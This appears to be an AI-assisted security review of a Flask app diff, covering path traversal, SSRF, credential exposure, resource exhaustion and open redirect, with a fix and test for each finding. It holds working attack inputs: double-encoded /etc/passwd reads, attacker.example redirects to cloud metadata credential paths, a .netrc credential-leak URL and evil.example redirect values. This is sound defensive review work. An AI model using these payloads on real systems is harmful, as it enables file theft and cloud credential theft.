8 findings (3 High, 4 Medium, 1 Low), 1 needing follow-up and 1 primitive in 1 changed file against main; 1 reviewed, 0 unfinished.

## Findings

### [High] C1: A signed-in user reads any file the app process can read by double-encoding the export name: `app.py:38`

- **Class**: path traversal, check and use on different forms (CWE-22) · **Confidence**: medium · **Lens**: L3
- **Attacker**: any signed-in user, with `GET /exports/%252fetc%252fpasswd` or `GET /exports/%252e%252e%252f%252e%252e%252fetc%252fpasswd`.
- **Path**:
  1. `app.py:35` routes `<path:name>`. The server decodes the path once, so `name` is `%2fetc%2fpasswd`.
  2. `app.py:38` checks that once-decoded string for `..` and a leading `/`, and finds neither.
  3. `app.py:40` decodes again with `unquote(name)` to `/etc/passwd`. `os.path.join("/srv/exports", "/etc/passwd")` drops the base, and `send_file` opens the result.
- **Root cause**: the guard checks one form of the name and the sink uses another. Invariant I2 (export reads stay under `/srv/exports`) holds only if the check runs after the last decode. `send_file` applies no directory containment of its own.
- **Evidence**: `app.py:38-40`
  ```python
  if ".." in name or name.startswith("/"):
      abort(400)
  return send_file(os.path.join(EXPORT_DIR, unquote(name)))
  ```
- **Counterevidence checked**: plain `../`, single-encoded `%2e%2e%2f` and a leading `/` are caught at `app.py:38` (C3). The repository has no proxy, server or Flask config.
- **Would change the grade**: the file read becomes forging any user's session if `SECRET_KEY` (`app.py:13`) can be read from a file. `/proc/self/environ` may come back empty, because `send_file` sizes from `os.stat`. With open sign-up the attacker is anyone, which is Critical.
- **Holds if**: login works in the deployed build (`app.py:14` registers no `user_loader`); the WSGI server decodes PATH_INFO exactly once; Werkzeug's path converter does not decode again.
- **Fix**: serve with `send_from_directory(EXPORT_DIR, name)` and drop the `unquote`. **Test**: both payloads above return 404; `GET /exports/report.csv` still returns the file.

### [High] C9: A signed-in user reads internal HTTP services by redirecting the webhook test past the IP check: `app.py:51`

- **Class**: SSRF, check applied to the first hop only (CWE-918) · **Confidence**: medium · **Lens**: L3
- **Attacker**: any signed-in user. They post `{"url": "http://attacker.example/r"}` and their server answers `302 Location: http://169.254.169.254/latest/meta-data/iam/security-credentials/`.
- **Path**:
  1. `app.py:46-49` resolves the host of the submitted URL and finds a public address.
  2. `app.py:51` `requests.get(url, timeout=5)` follows the redirect to the internal host, which nothing checks. GET follows up to 30 hops by default.
  3. `app.py:52` returns the internal status and the first 2,000 characters to the attacker.
- **Root cause**: invariant I3 (server-side fetches reach only public addresses) is enforced on the address submitted, not on each address the client connects to.
- **Evidence**: `app.py:49-52`: `if addr.is_private or addr.is_loopback or addr.is_link_local: abort(400)` then `resp = requests.get(url, timeout=5)`
- **Counterevidence checked**: the repository has no `allow_redirects`, `max_redirects`, response hook, custom Session or egress proxy. Literal internal IPs are blocked (C15).
- **Would change the grade**: IMDSv1 or Alibaba normal-mode metadata turns this into theft of cloud role credentials. With IMDSv2, GCP or Azure only (they need headers) and no internal HTTP service reachable from the host, this falls to Medium.
- **Holds if**: login works in the deployed build; requests follows redirects for GET by default (inferred).
- **Fix**: pass `allow_redirects=False`, or re-run the IP check on every `Location`. **Test**: a public URL answering `302` to `http://127.0.0.1:<port>/` returns no internal body; a public 200 URL still returns its status and body.

### [High] C10: A signed-in user reaches localhost or the metadata IP directly, because the check and requests parse different hosts from a backslash URL: `app.py:47`

- **Class**: SSRF, parser differential (CWE-918) · **Confidence**: medium · **Lens**: L3
- **Attacker**: any signed-in user, posting `{"url": "http://127.0.0.1:8080\@example.com/"}`.
- **Path**:
  1. `app.py:47` `urlparse(url).hostname` takes the text after the last `@` and gets `example.com`.
  2. `app.py:48-49` resolves `example.com` to a public address, which passes.
  3. `app.py:51` requests parses the same string with urllib3 `parse_url`, whose authority stops at `\`, and connects to `127.0.0.1:8080`. `app.py:52` returns the response.
- **Root cause**: the host that is checked is not the host that is fetched. One parse has to feed both the check and the connection.
- **Evidence**: `app.py:47`: `host = urlparse(url).hostname`, then `app.py:51`: `requests.get(url, timeout=5)`
- **Counterevidence checked**: nothing rejects `\` or userinfo, and nothing pins the IP. urllib3 is unpinned (requests 2.32.3 allows `>=1.21.1,<3`). urllib3 before 1.25 splits the authority like the stdlib, and there this claim fails.
- **Would change the grade**: the deployed urllib3 version. With full path control the payload reaches metadata paths directly; that part is less certain.
- **Holds if**: login works in the deployed build; the installed urllib3 ends the authority at `\` (recalled for 1.26 and 2.x, not read).
- **Fix**: reject a URL that contains `\` or has userinfo (`"\\" in url or "@" in urlparse(url).netloc`) before resolving. **Test**: `http://127.0.0.1:8080\@example.com/` returns 400; `https://example.com/hook` still fetches.

### [Medium] C11: A signed-in user beats the IP check with DNS that answers differently at fetch time: `app.py:48`

- **Class**: SSRF, time-of-check/time-of-use on DNS (CWE-367) · **Confidence**: medium · **Lens**: L3
- **Attacker**: any signed-in user who controls DNS for a domain, posting a hostname that has a TTL-0 rebinding answer, a public A record plus an internal AAAA record (`::1`), or several A records.
- **Path**:
  1. `app.py:48` `socket.gethostbyname` does one IPv4-only lookup, and `app.py:49` classifies that single address.
  2. `app.py:51` hands requests the hostname, not the checked address. requests resolves again with `getaddrinfo` and tries each address in turn.
  3. `app.py:52` returns the internal response.
- **Root cause**: the checked `addr` is never used for the connection, so I3 holds only when both lookups agree.
- **Evidence**: `app.py:48`: `addr = ipaddress.ip_address(socket.gethostbyname(host))`, then `app.py:51`: `requests.get(url, timeout=5)`
- **Counterevidence checked**: the repository has no IP pinning or resolver config. A caching resolver may defeat the rebinding variant but not the AAAA or multiple-record variants.
- **Would change the grade**: whether the host has IPv6 and whether its resolver caches across the two lookups.
- **Holds if**: login works in the deployed build; urllib3 connects using `getaddrinfo` with AF_UNSPEC (inferred).
- **Fix**: resolve once with `getaddrinfo`, require every address to pass, and connect to the pinned address (a transport adapter or an egress proxy). **Test**: a hostname with a public A record and an AAAA `::1` returns 400; a public-only hostname still fetches.

### [Medium] C12: A signed-in user fetches hosts in 100.64.0.0/10, including Alibaba Cloud metadata, which the denylist does not cover: `app.py:49`

- **Class**: SSRF, incomplete denylist (CWE-918) · **Confidence**: medium · **Lens**: L3
- **Attacker**: any signed-in user, posting `{"url": "http://100.100.100.200/latest/meta-data/"}`.
- **Path**:
  1. `app.py:47-48` gets `100.100.100.200` back unchanged.
  2. `app.py:49`: that address is not private, loopback or link-local, so it passes.
  3. `app.py:51-52` fetches it and returns the body.
- **Root cause**: the check lists three bad classes instead of requiring a global address. The shared address space (CGNAT, Tailscale and some Kubernetes networks) falls through.
- **Evidence**: `app.py:49`: `if addr.is_private or addr.is_loopback or addr.is_link_local:`
- **Counterevidence checked**: `is_private` covers 10/8, 172.16/12, 192.168/16, 169.254/16, 127/8 and 0/8, so only the non-global ranges outside those slip through.
- **Would change the grade**: on Alibaba ECS with a RAM role, this exposes cloud credentials (High). On a host that cannot route 100.64.0.0/10, it is Low.
- **Holds if**: login works in the deployed build.
- **Fix**: replace the three predicates with `if not addr.is_global: abort(400)`. **Test**: `http://100.100.100.200/` returns 400; a public host still fetches.

### [Medium] C24: A signed-in user makes the server send its stored `.netrc` credentials to an attacker host: `app.py:51`

- **Class**: credential exposure through ambient client config (CWE-522) · **Confidence**: medium · **Lens**: L3 (with L6: requests 2.32.3)
- **Attacker**: any signed-in user, posting `{"url": "http://<netrc-host>:@attacker.example/"}`. This uses CVE-2024-47081 in requests below 2.32.4. A `default` entry in `.netrc` answers any URL.
- **Path**:
  1. `app.py:47-49` checks `attacker.example`, which is public, and passes.
  2. `app.py:51` `requests.get` runs with the default `trust_env=True`. It looks up `.netrc` by the text before `:` and sends that entry's Basic credentials to `attacker.example`.
  3. The attacker's server receives the `Authorization` header.
- **Root cause**: the change makes the operator's ambient HTTP credentials apply to fetches that users control. The fetch needs no credentials at all.
- **Evidence**: `app.py:51`: `resp = requests.get(url, timeout=5)`, with requests pinned at `requirements.txt:2` (`requests==2.32.3`)
- **Counterevidence checked**: proxy credentials from the environment go to the proxy, not the target. The repository has no deployment file showing a `.netrc`.
- **Would change the grade**: with no `.netrc` and `NETRC` unset in the runtime, this drops to a hardening note. A high-value token in `.netrc` makes it High.
- **Holds if**: login works in the deployed build; the app process can read a `.netrc` with a matching or `default` entry; requests' netrc lookup works as recalled (not read).
- **Fix**: fetch through a `requests.Session()` with `trust_env = False`. **Test**: with `NETRC` pointing at a file that has an entry for `example.com`, a fetch of `http://example.com:@<test server>/` arrives with no `Authorization` header.

### [Medium] C13: A signed-in user ties up workers or exhausts memory through the webhook test: `app.py:51`

- **Class**: uncontrolled resource consumption (CWE-400) · **Confidence**: medium · **Lens**: L10
- **Attacker**: any signed-in user, pointing `url` at a server that sends one byte every 4 seconds, or an endless body.
- **Path**:
  1. `app.py:51` `timeout=5` bounds each connect and each read, not the total time. Without `stream=True`, requests reads the whole body.
  2. `app.py:52` `resp.text` decodes the whole body before `[:2000]` slices it.
  3. A few concurrent requests hold every worker or fill memory for all users. Nothing limits the rate.
- **Root cause**: the 2,000-character limit applies after the full download instead of bounding it.
- **Evidence**: `app.py:51-52`: `resp = requests.get(url, timeout=5)` / `return {"status": resp.status_code, "body": resp.text[:2000]}`
- **Counterevidence checked**: the repository has no worker, server or proxy timeout config. `gethostbyname` at `app.py:48` has no timeout either.
- **Would change the grade**: the worker model and server timeouts. A hard request deadline in front of the app bounds the slow-drip variant, but not the memory one.
- **Holds if**: login works in the deployed build.
- **Fix**: `requests.get(url, timeout=5, stream=True)`, read at most 2,000 bytes from `resp.raw` under an overall deadline, then close. **Test**: a target sending one byte every 4 seconds returns within about 10 seconds; a 1 GB body does not grow worker memory past a few MB.

### [Low] C5: After login, an attacker's link sends the user to an attacker site: `app.py:30`

- **Class**: open redirect (CWE-601) · **Confidence**: medium · **Lens**: L3
- **Attacker**: anyone. They send a victim a login link that carries `next=//evil.example`, or `next=/%09/evil.example`.
- **Path**:
  1. `app.py:29` reads `next` from the query string.
  2. `app.py:30` checks only `startswith("/")`, which `//evil.example` passes.
  3. `app.py:32` `redirect(nxt)` sends `Location: //evil.example`. The browser goes to `https://evil.example`, where a fake "session expired" page can ask for the password again.
- **Root cause**: the check treats every value that starts with `/` as same-site. A browser reads a leading `//` as a new host.
- **Evidence**: `app.py:29-32`: `nxt = request.args.get("next", "/")` / `if not nxt.startswith("/"): nxt = "/"` / `return redirect(nxt)`
- **Counterevidence checked**: absolute and `javascript:` values become `/` (C7). The repository has no OAuth or token flow, so this is a phishing bounce, not token theft.
- **Would change the grade**: a later flow that appends a token or code to the redirect target makes this High.
- **Holds if**: a login page (not in this repository) forwards the page's `next` into the `POST /login` action, and login works in the deployed build.
- **Fix**: `if not nxt.startswith("/") or nxt.startswith(("//", "/\\")) or urlsplit(nxt).netloc: nxt = "/"`. **Test**: `POST /login?next=//evil.example` redirects to `/`; `next=/dashboard` still redirects to `/dashboard`.

## Needs follow-up

- **C2: Any signed-in user may download other users' exports**, `app.py:35-40`. The handler never reads `current_user`, and it serves any name under the shared `/srv/exports` (`app.py:15`).
  Settling fact: whether each export file belongs to one user. The code that writes exports, and its naming scheme, are not in this repository. If exports are per-user with guessable names, this is Medium.

## Primitives

- C8: login CSRF. `POST /login` (`app.py:23-28`) accepts a cross-site form with no CSRF token or Origin check. To be usable it needs a feature where a signed-in victim saves data under the account. It would give the attacker whatever the victim leaves in the attacker's account. No chain uses it; with C5 it only lands the victim on a site the attacker already controls.

## Hardening notes

- C17: `POST /login` (`app.py:23-27`) has no limit on failed attempts and no `MAX_CONTENT_LENGTH`, so unlimited password guesses and whole-body form parsing happen before `authenticate` runs.

## Threat model updates

- `app.py:23`: new anonymous surface `POST /login` with a caller-chosen redirect target (`app.py:29`). Invariant I1 rests on `app.py:30`.
- `app.py:35`: new file-serving surface for any signed-in user, with no owner binding. I2 rests on `app.py:38` and is undone by the decode at `app.py:40`.
- `app.py:43`: new egress surface. A server-side GET to a user-chosen URL, with the response returned (`app.py:51-52`). I3 rests on `app.py:49`.
- `app.py:14`: `login_required` (`app.py:36`, `app.py:44`) assumes a `user_loader` that is not registered, and `users.authenticate` is a stub (`users.py:1-3`).

## Coverage

- Mode: diff against `main`, merge-base `b8ddf606f4ce`.
- Threat model: one Flask 3.0.3 app with Flask-Login 0.6.3 and requests 2.32.3. Owners' threat model file: none, and no SECURITY.md.
  Attackers: an anonymous internet user (`/login`), any signed-in user (`/exports`, `/integrations/webhook-test`), and a third-party site.
  Boundaries that mattered: export containment (`app.py:38`, `app.py:40`), the egress IP check (`app.py:47-49`) and the redirect target (`app.py:30`).
  Assumed: the deployed build registers a `user_loader` and a real `authenticate`.
- Counts: 1 reviewed (`app.py`), 0 not security-relevant, 0 unfinished.
- Suppressed:
  - C3 plain or single-encoded traversal: `../x`, `%2e%2e%2f` and `%2fetc` reach `app.py:38` as `..` or a leading `/` and get 400. Only double encoding (C1) passes.
  - C6 header injection through `next`: `/%0d%0aSet-Cookie:x` reaches `app.py:32`. Werkzeug refuses CR and LF in header values (inferred), so the result is a 500.
  - C7 absolute or script `next`: `https://evil.example`, `javascript:alert(1)` and `\\evil.example` fail `startswith("/")` at `app.py:30` and become `/`.
  - C15 literal internal IPv4: `127.1`, `0x7f000001`, `2130706433`, `0.0.0.0` and `169.254.169.254` are classified after `inet_aton` and blocked at `app.py:49`.
  - C16 literal IPv6: `[::1]` and `[fd00:ec2::254]` make the IPv4-only `gethostbyname` (`app.py:48`) raise. `[::ffff:127.0.0.1]` maps to 127.0.0.1 and is blocked.
  - C18 CSRF on the webhook test: `request.json` (`app.py:46`) returns 415 for `text/plain` and form encodings. `application/json` forces a preflight, and no CORS header answers it.
  - C21 committed secrets: `app.py:13` reads `SECRET_KEY` from the environment with no fallback, and neither commit adds a credential literal.
  - C23 OPTIONS bypass of `login_required`: Flask answers OPTIONS automatically without calling the views (`app.py:35-52`). HEAD still requires login.
  - Also suppressed: C4, C14, C19, C20, C22.
- Process notes: an independent auditor subagent started before the reviewer read the change. Three fresh-context validators decided all 24 candidates, and C24 overturned the auditor's ruling.
  No investigators ran: the scope was one file. No deep mode and no opt-in passes.
  The auditor ran stdlib Python parsing checks but no project code. No repository text addressed reviewers.
